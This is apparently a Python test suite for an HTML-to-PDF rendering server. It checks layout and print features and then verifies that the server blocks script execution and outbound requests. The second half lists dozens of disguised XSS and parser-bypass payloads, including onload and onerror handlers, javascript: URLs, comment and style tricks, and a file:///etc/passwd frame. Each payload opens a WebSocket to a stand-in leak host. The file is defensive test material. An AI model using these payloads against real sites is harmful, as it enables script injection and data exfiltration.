"""Documents without a script, which a server may print by a shorter way, and those that only look so.

The documents below are printed the same whether or not the server treats them specially: as if
scripts could run, animations had played, and somebody had scrolled to the end.
"""

import html
import time
from urllib.parse import quote

from . import pdf
from .case import DENIED, Case, either
from .server import Target
from .test_network import ASSETS, REFUSED, NetworkCase

LETTER = (612, 792)
RED, GREEN, BLUE, MAGENTA = (1, 0, 0), (0, 1, 0), (0, 0, 1), (1, 0, 1)
PIXEL = "data:image/gif;base64,R0lGODlhAQABAPAAAP8AAP///yH5BAAAAAAALAAAAAABAAEAAAICRAEAOw=="


def square(color):
    """The URL of a drawing: a square of one inch."""
    return "data:image/svg+xml," + quote(
        f"<svg xmlns='http://www.w3.org/2000/svg' width='96' height='96'><rect width='96' height='96' fill='{color}'/></svg>")


class ScriptFreeTests(Case):
    env = {}

    def check(self, documents):
        """Each document is (HTML, the text of each page[, colors and options]) by label.

        The colors are those of filled boxes, by page or, as one set, of all pages.
        """
        sent = {label: ("<!DOCTYPE html>" + document, more[0].get("options", {}) if more else {})
                for label, (document, _, *more) in documents.items()}
        for label, response in self.convert_all(sent).items():
            _, texts, *more = documents[label]
            expected = more[0] if more else {}
            with self.subTest(label):
                self.assert_converted(response)
                pages = pdf.Pdf(response.body).pages
                self.assertEqual([page.text for page in pages], texts)
                self.assertEqual([page.size for page in pages], expected.get("sizes", [LETTER] * len(texts)))
                if "colors" in expected:
                    fills = {color for page in pages for color, _ in page.fills}
                    self.assertEqual(fills & {RED, GREEN, BLUE, MAGENTA, (0.5, 0.5, 0)}, expected["colors"])
                if "images" in expected:
                    self.assertEqual(sum(page.images for page in pages), expected["images"])
                if "fonts" in expected:
                    self.assertEqual(set().union(*(page.fonts for page in pages)), expected["fonts"])

    def test_text_and_fonts(self):
        documents = {
            "a local font": ("<style>@font-face{font-family:f;src:local('Liberation Mono')}</style><p style='font-family:f'>mono",
                             ["mono"], {"fonts": {"LiberationMono"}}),
            "generic fonts": ("<p>a<p style='font-family:sans-serif'>b<b>c</b>", ["abc"],
                              {"fonts": {"LiberationSerif", "LiberationSans", "LiberationSans-Bold"}}),
            "right to left": ("<p dir=rtl lang=he>\u05e9\u05dc<p>\u00e9e\u0301", ["\u05dc\u05e9\u00e9\u00e9"]),
            "generated": ("<style>body{counter-reset:c}h2::before{counter-increment:c;content:counter(c) '. '}q{quotes:'<' '>'}"
                          "</style><h2>a</h2><h2>b</h2><q>c</q><ol start=3><li>x<li>y</ol>", ["1.a2.b<c>3.x4.y"]),
            "a charset that is not the document's": ("<meta charset=iso-8859-1><p>\u00e9\u20ac", ["\u00e9\u20ac"]),
            "sixty pages": ("<p>" + "<p style='break-after:page'>word</p>" * 60, ["word"] * 60),
        }
        if Target.in_docker():
            font = self.server.shell("base64 -w0 /usr/share/fonts/truetype/liberation/LiberationMono-Regular.ttf")
            face = "<style>@font-face{font-family:f;%ssrc:url(data:font/ttf;base64," + font + ")}</style><p style='font-family:f'>mono"
            documents["a font in the document"] = (face % "", ["mono"], {"fonts": {"LiberationMono"}})
            documents["a font that may come late"] = (face % "font-display:swap;", ["mono"], {"fonts": {"LiberationMono"}})
        self.check(documents)

    def test_images_and_drawings(self):
        self.check({
            # A picture is chosen while the page is laid out for a screen.
            "pictures": (
                f"<img src='{PIXEL}' width=50 height=50><picture><source media=print srcset=\"{square('lime')}\">"
                f"<img src=\"{square('red')}\"></picture><img decoding=async src=\"{square('blue')}\">x",
                ["x"], {"colors": {RED, BLUE}, "images": 1}),
            "by size": (f"<img sizes=100vw srcset=\"{square('red')} 10w, {square('blue')} 4000w\" style='width:1in'>x", ["x"],
                        {"colors": {BLUE}}),
            "SVG": ("<svg width=200 height=100><defs><g id=g><rect width=50 height=50 fill='#f0f'/></g></defs><use href='#g'/>"
                    "<text x=60 y=20>label</text><foreignObject x=100 y=0 width=90 height=50><p style='margin:0'>foreign</p>"
                    "</foreignObject></svg>", ["labelforeign"], {"colors": {MAGENTA}}),
        })

    def test_images_nobody_scrolled_to(self):
        # In a browser, loading does not wait for lazy images, so .NET misses some now and then, but not always.
        def lazy(color):
            return f"<img loading=lazy style='display:block' src=\"{square(color)}\">"

        for label, document, texts in (
            ("at the end of a long page", "<div style='height:60in'>top</div>" + lazy("red") + lazy("lime") + lazy("blue") + "end",
             ["top", "", "", "", "", "", "end"]),
            ("on pages of their own", "".join(f"<section style='break-after:page'>{n}{lazy(color)}</section>"
                                              for n, color in enumerate(["red", "lime", "blue"] * 4)), [str(n) for n in range(12)]),
        ):
            with self.subTest(label):
                drawn = []
                for response in self.convert_all({n: ("<!DOCTYPE html>" + document, {}) for n in range(8)}).values():
                    self.assert_converted(response)
                    pages = pdf.Pdf(response.body).pages
                    self.assertEqual([page.text for page in pages], texts)
                    drawn.append(sum(color in (RED, GREEN, BLUE) for page in pages for color, _ in page.fills))
                worst = either(rust=min, dotnet=max, because="An image that is missing is missing for the reader.")
                self.assertEqual(worst(drawn), document.count("<img"), drawn)

    def test_content_that_is_drawn_when_seen(self):
        style = "<style>section{content-visibility:%s;contain-intrinsic-size:1px 40px;break-inside:avoid}div{height:3in}</style>"
        sections = "".join(f"<section>s{n}<div>body{n}</div></section>" for n in range(9))
        self.check({
            "content-visibility: auto": (style % "auto" + sections, [
                "s0body0s1body1s2body2", "s3body3s4body4s5body5", "s6body6s7body7s8body8"]),
            "content-visibility: hidden": ("<p>a<div style='content-visibility:hidden'>hidden</div><p>b", ["ab"]),
        })

    def test_animations(self):
        def animated(animation, body="<div>x</div>"):
            return "<style>@keyframes k{from{background:#f00}to{background:#0f0}}div{height:1in;animation:k %s}</style>%s" % (
                animation, body)

        self.check({
            "one that takes days": (animated("1000000s forwards"), ["x"], {"colors": either(
                rust={GREEN}, dotnet={RED}, because="What an animation reveals belongs to the document, however long it takes.")}),
            "one that has not begun": (animated("1s 1000s; background:#00f"), ["x"], {"colors": {BLUE}}),
            "a paused one": (animated("10s -5s linear paused"), ["x"], {"colors": {(0.5, 0.5, 0)}}),
        })
        # .NET may print the document before a short one ends, but not every time: the clock runs. The rows
        # give it a little longer.
        appearing = ("<!DOCTYPE html><style>@keyframes k{from{visibility:hidden}to{visibility:visible}}div{animation:k 1ms forwards}"
                     "</style><div>shown</div>" + "".join(f"<p>row{n}" for n in range(3000)))
        responses = self.convert_all({n: (appearing, {}) for n in range(8)}).values()
        enough = either(rust=all, dotnet=any, because="The same document must give the same PDF.")
        self.assertTrue(enough(pdf.Pdf(response.body).pages[0].text.startswith("shown") for response in responses))

    def test_style_sheets_for_print(self):
        self.check({
            "media": ("<style>@media screen{.p{display:none}}@media print{.s{display:none}}</style><p class=s>screen<p class=p>print",
                      ["print"]),
            "sheets in the document": (
                "<link rel=stylesheet href='data:text/css,p{background:%23f00}'><style>@import 'data:text/css,div{background:%230f0}';"
                "</style><p>a<div>b</div>", ["ab"], {"colors": {RED, GREEN}}),
            "the paper's size": (
                "<style>p{display:none}@media (min-width:600px){.a{display:block}}@media (max-width:599px){.b{display:block}}"
                "@media (orientation:portrait){.c{display:block}}@media (orientation:landscape){.d{display:block}}</style>"
                "<p class=a>wide<p class=b>narrow<p class=c>portrait<p class=d>landscape", ["wideportrait"]),
            "containers": ("<style>div{container-type:inline-size}p{display:none}@container (min-width:300px){p{display:block}}</style>"
                           "<div><p>big</div>", ["big"]),
            "columns, grid, and a fixed footer": (
                "<div style='columns:2;height:2in'>" + "".join(f"<p>c{n}</p>" for n in range(4)) + "</div><div style='display:grid;"
                "grid-template-columns:1fr 1fr'><b>g1</b><b>g2</b></div><div style='display:flex;flex-direction:row-reverse'><i>f1</i>"
                "<i>f2</i></div><div style='position:fixed;bottom:0'>fixed</div><section style='break-before:page'>next</section>",
                ["c0c1c2c3g1g2f2f1fixed", "nextfixed"]),
        })

    def test_page_rules(self):
        rules = ("<style>@page{size:5in 4in;margin:1in}@page wide{size:8in 3in}section{break-after:page}.w{page:wide}</style>"
                 "<section>one</section><section class=w>two</section><section>three</section>")
        boxes = ("<style>@page{margin:1in;@top-center{content:'head'}@bottom-right{content:counter(page) ' of ' counter(pages)}}"
                 "section{break-after:page}</style><section>one</section><section>two</section>")
        pages = ["one", "two", "three"]
        self.check({
            "sizes": (rules, pages, {"sizes": [(360, 288), (576, 216), (360, 288)], "options": {"preferCSSPageSize": True}}),
            "sizes that are not asked for": (rules, pages, {"sizes": [(792, 612)] * 3}),
            "margin boxes": (boxes, ["head1of2one", "head2of2two"]),
            "header and footer": ("<title>T</title><p>x", ["xHT1/1"], {"options": {
                "displayHeaderFooter": True, "headerTemplate": "<b style='font-size:12px'>H<span class=title></span></b>",
                "footerTemplate": "<b style='font-size:12px'><span class=pageNumber></span>/<span class=totalPages></span></b>",
            }}),
        })

    def test_forms_and_tables(self):
        self.check({
            "a form": (
                "<form><input value=text><input type=checkbox checked><input placeholder=hint><input type=password value=abc>"
                "<textarea>area</textarea><select><option>one<option selected>two</select><input type=button value=press>"
                "<button>push</button><input type=number value=5><fieldset><legend>legend</legend>f</fieldset></form>",
                ["texthint\u2022\u2022\u2022areatwopresspush5legendf"]),
            "a table over two pages": (
                "<style>td{height:1in}</style><table border=1><thead><tr><th>head<tfoot><tr><td>foot<tbody>"
                + "".join(f"<tr><td>r{n}" for n in range(12)) + "</table>",
                ["headr0r1r2r3r4r5r6r7r8foot", "headr9r10r11foot"]),
            "what is closed": (
                "<details><summary>sum</summary>closed</details><details open><summary>sum2</summary>open</details><dialog>no</dialog>"
                "<dialog open>yes</dialog><div popover>no</div><template>no</template>", ["sumsum2openyes"]),
        })

    def test_scripts_count_as_enabled(self):
        self.check({
            "noscript": ("<p>a<noscript><p>without scripts</noscript><p>b", ["ab"]),
            "noscript in the head": ("<head><noscript><style>p{display:none}</style></noscript></head><p>shown", ["shown"]),
            "the media feature": ("<style>p{display:none}@media (scripting:none){.a{display:block}}@media (scripting:enabled){.b"
                                  "{display:block}}</style><p class=a>none<p class=b>enabled", ["enabled"]),
        })

    def test_frames_and_shadows(self):
        self.check({
            "a frame": ("<iframe srcdoc='<p>inner'></iframe><p>outer", ["innerouter"]),
            "a shadow": ("<div><template shadowrootmode=open><p>shadow</p><slot></slot></template>light</div>", ["shadowlight"]),
            "malformed": ("<b><p>a</b>b<table><p>c<tr><td>d</table><li>e</i></b>&nosuch;&copy;", ["abcde&nosuch;\u00a9"]),
        })


# What the scripts below do. Only the browser's reports on the network tell of a WebSocket: neither
# interception nor a proxy that refuses HTTP requests is asked. %d becomes the document's number, so
# that a listener can say which one reached it.
CODE = "new WebSocket('ws://assets.test/leak-%d')"
SCRIPT, SVG = f"<script>{CODE}</script>", f'<svg onload="{CODE}"></svg>'
SVG_FILE = f'<svg xmlns="http://www.w3.org/2000/svg" onload="{CODE}"/>'


def attribute(text):
    return html.escape(text)


def percent(text):
    return quote(text, safe="").replace("%25d", "%d")


# Documents that run the script, however little they look like it.
RUNS = {
    "a script": SCRIPT, "upper case": f"<SCRIPT>{CODE}</SCRIPT>", "white space in the tags": f"<ScRiPt\n>{CODE}</sCrIpT\t>",
    "a slash in the tag": f"<script/x>{CODE}</script/>", "a module": f"<script type=module>{CODE}</script>",
    "a script in a URL": f'<script src="data:text/javascript,{percent(CODE)}"></script>',
    "onload": SVG, "upper-case onload": f'<SVG ONLOAD="{CODE}">', "no quotes": f"<svg onload={CODE.replace(' ', '/**/')}>",
    "white space around the equals sign": f'<svg onload \n=\t "{CODE}">', "a slash for white space": f'<svg/onload="{CODE}">',
    "a form feed for white space": f'<svg\x0conload="{CODE}">', "a carriage return for it": f'<svg\ronload="{CODE}">',
    "no white space after a quote": f'<svg class="a"onload="{CODE}">', "a bracket in an attribute": f'<svg class=">"onload="{CODE}">',
    "entities in the value": f'<svg onload="{CODE.replace("W", "&#87;").replace("(", "&lpar;")}">',
    "a script in SVG": f"<svg><script>{CODE}</script></svg>", "entities in it": f"<svg><script>{CODE.replace('W', '&#87;')}</script></svg>",
    "CDATA in it": f"<svg><script><![CDATA[{CODE}]]></script></svg>",
    "a script of SVG in a URL": f'<svg><script href="data:text/javascript,{percent(CODE)}"/></svg>',
    "the start of an animation in SVG": f'<svg><set onbegin="{CODE}" attributeName=x to=1></svg>',
    "HTML in SVG": f'<svg><foreignObject><img src=x: onerror="{CODE}"></foreignObject></svg>',
    # In SVG and MathML, style is an element like any other, and its content is not text.
    "style in MathML": f'<math><style><img src=x: onerror="{CODE}"></style></math>',
    "style in SVG": f'<svg><style><img src=x: onerror="{CODE}"></style></svg>',
    "HTML in MathML": f'<math><annotation-xml encoding="text/html"><script>{CODE}</script></annotation-xml></math>',
    "after a style": f"<style>p{{}}</style>{SVG}", "a comment that a style ends": f"<style><!--</style>{SVG}-->",
    "a string that a style ends": f'<style>a[title="</style>{SVG}"]{{}}</style>', "an odd end of a style": f"<style></STYLE\n>{SVG}</style>",
    "the load of a style": f'<style onload="{CODE}">p{{}}</style>', "a comment that a title ends": f"<title><!--</title>{SVG}-->",
    "a tag that a style's attributes hide": f"<style {SVG}</style>", "after a text area": f"<textarea></textarea >{SVG}",
    "an attribute that noscript ends": f'<noscript><p title="</noscript>{SVG}"></noscript>',
    "an attribute that noembed ends": f'<noembed><p title="</noembed>{SVG}"></noembed>',
    "an attribute that a frame ends": f'<iframe><p title="</iframe>{SVG}"></iframe>', "an xmp that ends": f"<xmp></xmp>{SVG}",
    "a declared shadow": f"<div><template shadowrootmode=open>{SVG}</template></div>", "a select": f"<select><option>{SCRIPT}</select>",
    "a table": f"<table>{SVG}</table>",
    "an empty comment": f"<!-->{SVG}-->", "another empty comment": f"<!--->{SVG}-->", "a comment that ends with !": f"<!-- --!>{SVG} -->",
    "a comment in a comment": f"<!-- <!-- -->{SVG} -->", "a bogus comment": f"<!x>{SVG}", "a processing instruction": f"<?xml version='1.0'>{SVG}?>",
    "a bogus end tag": f"</ x>{SVG}", "CDATA in HTML": f"<![CDATA[>{SVG}]]>", "a doctype that ends": f'<!DOCTYPE html PUBLIC ">{SVG}">',
    "a null character first": f"\0{SVG}", "a null character between attributes": f'<svg \0 onload="{CODE}">',
    "a null character in an attribute": f'<svg class="\0" onload="{CODE}">', "one in a script": f"<script>/*\0*/{CODE}</script>",
    "one in a comment": f"<!--\0-->{SVG}", "a quote that is closed late": f"<p title='>{SVG}'>{SVG}", "two brackets": f'<<svg onload="{CODE}">',
    "a bracket in the text": f"a < b {SVG}",
    "srcdoc": f'<iframe srcdoc="{attribute(SCRIPT)}"></iframe>', "upper-case srcdoc": f'<IFRAME SRCDOC="{attribute(SVG)}"></IFRAME>',
    "srcdoc in numbers": '<iframe srcdoc="%s"></iframe>' % "".join(f"&#{ord(c)};" for c in SCRIPT.replace("%d", "\1")).replace("&#1;", "%d"),
    "a sandbox that allows scripts": f'<iframe sandbox="allow-scripts" srcdoc="{attribute(SCRIPT)}"></iframe>',
    "javascript: in a frame": f'<iframe src="javascript:{CODE}"></iframe>', "the same with white space": f'<iframe src=" Java\tscr\nipt:{CODE}"></iframe>',
    "the same with entities": f'<iframe src="&#106;avascript&colon;{CODE}"></iframe>',
    "the same with a control character": f'<iframe src="\x01javascript:{CODE}"></iframe>',
    "the same with percent signs": f'<iframe src="javascript:{percent(CODE)}"></iframe>',
    "javascript: in a frame set": f'<frameset><frame src="javascript:{CODE}"></frameset>',
    "the body's load": f'<body onload="{CODE}">x', "a second body": f'<p>x<body onload="{CODE}">', "pageshow": f'<body onpageshow="{CODE}">x',
    "a frame set's load": f'<frameset onload="{CODE}"><frame></frameset>',
    "an image that fails": f'<img src=x: onerror="{CODE}">', "an image without an address": f'<img src="" onerror="{CODE}">',
    "an image that loads": f'<img src="{PIXEL}" onload="{CODE}">', "image for img": f'<image src=x: onerror="{CODE}">',
    "a frame that loads": f'<iframe onload="{CODE}"></iframe>', "a video": f'<video src=x: onerror="{CODE}"></video>',
    "a style sheet that loads": f'<link rel=stylesheet href="data:text/css,p" onload="{CODE}">', "an image button": f'<input type=image src=x: onerror="{CODE}">',
    "open details": f'<details open ontoggle="{CODE}">x</details>',
    "content that comes into view": f'<p style="content-visibility:auto" oncontentvisibilityautostatechange="{CODE}">x',
}
# These run it, or ask for something the policy denies, but .NET may print them before they get to it.
TOO_LATE = {
    "srcdoc in srcdoc": f'<iframe srcdoc="{attribute(f"""<iframe srcdoc="{attribute(SCRIPT)}"></iframe>""")}"></iframe>',
    "a page in a URL": f'<iframe src="data:text/html,{percent(SCRIPT)}"></iframe>',
    "the same in upper case": f'<iframe src="DATA:TEXT/HTML,{percent(SCRIPT)}"></iframe>',
    "SVG in a URL": f'<iframe src="data:image/svg+xml,{percent(SVG_FILE)}"></iframe>',
    "XML in a URL": f"""<iframe src="data:text/xml,{percent(f'<h:script xmlns:h="http://www.w3.org/1999/xhtml">{CODE}</h:script>')}"></iframe>""",
    "an object": f'<object data="data:text/html,{percent(SCRIPT)}"></object>', "an embedded page": f'<embed src="data:text/html,{percent(SCRIPT)}">',
    "an object that is SVG": f'<object data="data:image/svg+xml,{percent(SVG_FILE)}"></object>',
    "the start of an animation": f'<style>@keyframes k{{}}</style><p style="animation:k 1s" onanimationstart="{CODE}">x',
    "its end": f'<style>@keyframes k{{}}</style><p style="animation:k 1ms" onanimationend="{CODE}">x',
    "focus": f'<input autofocus onfocus="{CODE}">',
    "the print itself": f'<body onbeforeprint="{CODE}">x', "after the print": f'<body onafterprint="{CODE}">x', "a source of a video": f'<video><source src=x: onerror="{CODE}"></video>',
}
# Chromium asks for this one some time after the print, or not at all.
AFTER_THE_PRINT = {"a picture for print": '<picture><source media=print srcset="http://assets.test/leak-%d"><img></picture>'}
# These look as if they did, and are printed.
DOES_NOT_RUN = {
    "another type": f'<script type="text/x">{CODE}</script>', "a script without an end": f"<script>{CODE}",
    "a vertical tab": f'<svg\x0bonload="{CODE}">', "a no-break space": f'<svg\u00a0onload="{CODE}">',
    "the second onload": f'<svg onload="0" onload="{CODE}">', "an entity in the name": f'<svg &#111;nload="{CODE}">',
    "a prefix": f"<svg><svg:script>{CODE}</svg:script></svg>", "a script in MathML": f"<math><script>{CODE}</script></math>",
    "a link in MathML": f'<math href="javascript:{CODE}">x</math>', "a script in a style": f"<style>{SCRIPT}</style>",
    "a style that does not end": f"<style></stylex>{SCRIPT}", "a script in a title": f"<title>{SCRIPT}</title>",
    "a script in a text area": f"<textarea>{SCRIPT}</textarea>", "a script in xmp": f"<xmp>{SCRIPT}</xmp>",
    "a script in noscript": f"<noscript>{SCRIPT}</noscript>", "a script in noframes": f"<noframes>{SCRIPT}</noframes>",
    "a template": f"<template>{SCRIPT}{SVG}</template>", "plaintext": f"<plaintext>{SCRIPT}", "a comment": f"<!-- {SCRIPT} -->",
    "a comment without an end": f"<!-- {SCRIPT}", "a comment that seems to end": f"<!-- -- >{SVG} -->",
    "a null character in the tag": f"<scr\0ipt>{CODE}</scr\0ipt>", "one after the tag": f"<script\0>{CODE}</script>",
    "one in onload": f'<svg on\0load="{CODE}">', "one for white space": f'<svg\0onload="{CODE}">',
    "a tag without an end": f'<svg onload="{CODE}"', "a tag in a tag": f'<p <svg onload="{CODE}">x', "a quote without an end": f'<p title="{SVG}',
    "an end tag's attributes": f'</svg onload="{CODE}">x', "a sandbox": f'<iframe sandbox srcdoc="{attribute(SCRIPT)}"></iframe>',
    "javascript: in a link": f'<a href="javascript:{CODE}" autofocus>x</a>', "javascript: in a form": f'<form action="javascript:{CODE}"></form>',
    "javascript: in an object": f'<object data="javascript:{CODE}"></object>', "SVG as an image": f'<img src="data:image/svg+xml,{percent(SVG_FILE)}">',
    "a refresh to javascript:": f'<meta http-equiv=refresh content="0;url=javascript:{CODE}">',
    "a refresh to data:": f'<meta http-equiv=refresh content="0;url=data:text/html,{percent(SCRIPT)}">',
    "text": f"<pre>{html.escape(SCRIPT)}</pre>",
}
LEAK = f"{ASSETS}/leak-%d"
# Without any script, these ask for something the policy denies.
ASKS = {
    "a lazy image": f'<img loading=lazy src="{LEAK}">', "a lazy image far below": f'<div style="height:200in"></div><img loading=lazy src="{LEAK}">',
    "srcset": f'<img srcset="{LEAK} 2x">',
    "entities in the address": f'<img src="&#104;ttp://assets.test/leak-%d">', "an address in upper case": "<IMG SRC=HTTP://ASSETS.TEST/leak-%d>",
    "the body's background": f'<body background="{LEAK}">', "a video": f'<video src="{LEAK}"></video>', "a poster": f'<video poster="{LEAK}"></video>',
    "a sound": f'<audio autoplay src="{LEAK}"></audio>', "an object": f'<object data="{LEAK}"></object>', "an embedded page": f'<embed src="{LEAK}">',
    "a lazy frame": f'<div style="height:200in"></div><iframe loading=lazy src="{LEAK}"></iframe>', "a frame set": f'<frameset><frame src="{LEAK}"></frameset>',
    "an image in SVG": f'<svg><image href="{LEAK}"/></svg>', "a filter in SVG": f'<svg width=9 height=9><filter id=f><feImage href="{LEAK}"/></filter><rect width=9 height=9 filter="url(#f)"/></svg>',
    "a style sheet for the screen": f'<link rel=stylesheet media=screen href="{LEAK}">', "an import": f'<style>@import "{LEAK}";</style>',
    "a font": f'<style>@font-face{{font-family:f;src:url({LEAK})}}</style><p style="font-family:f">x', "an escape in CSS": '<p style="background:url(\\68 ttp://assets.test/leak-%d)">x',
    "a background for print": f"<style>@media print{{p{{background:url({LEAK})}}}}</style><p>x", "a margin box": f"<style>@page{{@top-left{{content:url({LEAK})}}}}</style><p>x",
    "generated content": f"<style>p::before{{content:url({LEAK})}}</style><p>x", "a mask": f'<p style="mask-image:url({LEAK})">x',
    "a preload": f'<link rel=preload as=image href="{LEAK}">', "a refresh": f'<p>x<meta http-equiv="refresh" content="0; {LEAK}">',
    "a base": '<base href="http://assets.test/"><img src="leak-%d">', "an image in a frame": f"<iframe srcdoc=\"<img src='{LEAK}'>\"></iframe>",
}
# And these are not even tried, so the document is printed.
ASKS_NOTHING = {
    "a prefetch": f'<link rel=prefetch href="{LEAK}">', "a connection": f'<link rel=preconnect href="{ASSETS}">', "a name": f'<link rel=dns-prefetch href="{ASSETS}">',
    "an icon": f'<link rel=icon href="{LEAK}">', "a manifest": f'<link rel=manifest href="{LEAK}">', "a late refresh": f'<meta http-equiv=refresh content="3600;url={LEAK}">',
    "a report": f"<meta http-equiv=Content-Security-Policy content=\"img-src 'none'; report-uri {LEAK}\"><img src=\"{PIXEL}\">",
    "a link": f'<a href="{LEAK}" ping="{LEAK}">x</a>', "a form": f'<form action="{LEAK}"></form>', "a local file": '<iframe src="file:///etc/passwd"></iframe>',
    "an image in an image": f"<img src=\"data:image/svg+xml,{percent(f'<svg xmlns=' + chr(39) + 'http://www.w3.org/2000/svg' + chr(39) + '><image href=' + chr(39) + LEAK + chr(39) + '/></svg>')}\">",
    "a rule for scripts": '<script type=speculationrules>{"prefetch":[{"source":"list","urls":["%s"]}]}</script>' % LEAK,
    "a template": f'<template><img src="{LEAK}"></template>', "a comment": f'<!-- <img src="{LEAK}"> -->', "noscript": f'<noscript><img src="{LEAK}"></noscript>',
}


class DisguisedTests(NetworkCase):
    """No script and no request gets out, whatever the document looks like, and none fails silently."""

    cost = 7
    # .NET prints before the document has loaded, now and then also before the first script of RUNS has run.
    TOLD = either(
        rust=["denied"], dotnet=["denied", "printed"], because="Whoever sends a document that breaks the rules should learn it.")

    def check(self, documents, *outcomes):
        """Every document has one of the outcomes, "denied" or "printed", and leaves no trace on the network."""
        numbered = {
            label: ("<!DOCTYPE html>" + document.replace("%d", str(n)), {}) for n, (label, document) in enumerate(documents.items())
        }
        self.assets.traffic()
        responses = self.convert_all(numbered)
        time.sleep(0.5)  # for a request that outlives its document
        # Even a connection without a request would be a way out. The number names the document.
        self.assertEqual(self.assets.traffic(), [])
        for label, response in responses.items():
            with self.subTest(label):
                if "denied" in outcomes and response.status != 200:
                    self.assert_problem(response, 422, "PolicyDenied", DENIED, REFUSED)
                elif "denied" in outcomes and not response.complete:
                    pass  # Found out while the PDF was on its way, the violation breaks it off.
                else:
                    self.assertIn("printed", outcomes, "a script ran, or a request was made, and nobody was told")
                    self.assert_converted(response)

    def test_a_script_in_disguise_is_denied(self):
        self.check(RUNS, *self.TOLD)

    def test_a_script_that_may_come_too_late(self):
        self.check(TOO_LATE, *self.TOLD)

    def test_what_comes_after_the_print_is_harmless(self):
        self.check(AFTER_THE_PRINT, "denied", "printed")

    def test_what_is_no_script_is_printed(self):
        self.check(DOES_NOT_RUN, "printed")

    def test_requests_without_a_script_are_denied(self):
        self.check(ASKS, *self.TOLD)

    def test_what_asks_for_nothing_is_printed(self):
        self.check(ASKS_NOTHING, "printed")

    def test_scripts_in_a_header_or_footer_do_not_run(self):
        for code in (SCRIPT, SVG, f'<img src=x: onerror="{CODE}">', f'<img src="{LEAK}">'):
            with self.subTest(code):
                template = "<b style='font-size:12px'>head" + code.replace("%d", "0") + "</b>"
                document = self.server.pdf("<!DOCTYPE html><p>x", displayHeaderFooter=True, headerTemplate=template, footerTemplate="<i></i>")
                self.assertEqual(document.text, "xhead")
        time.sleep(0.5)
        self.assertEqual(self.assets.traffic(), [])
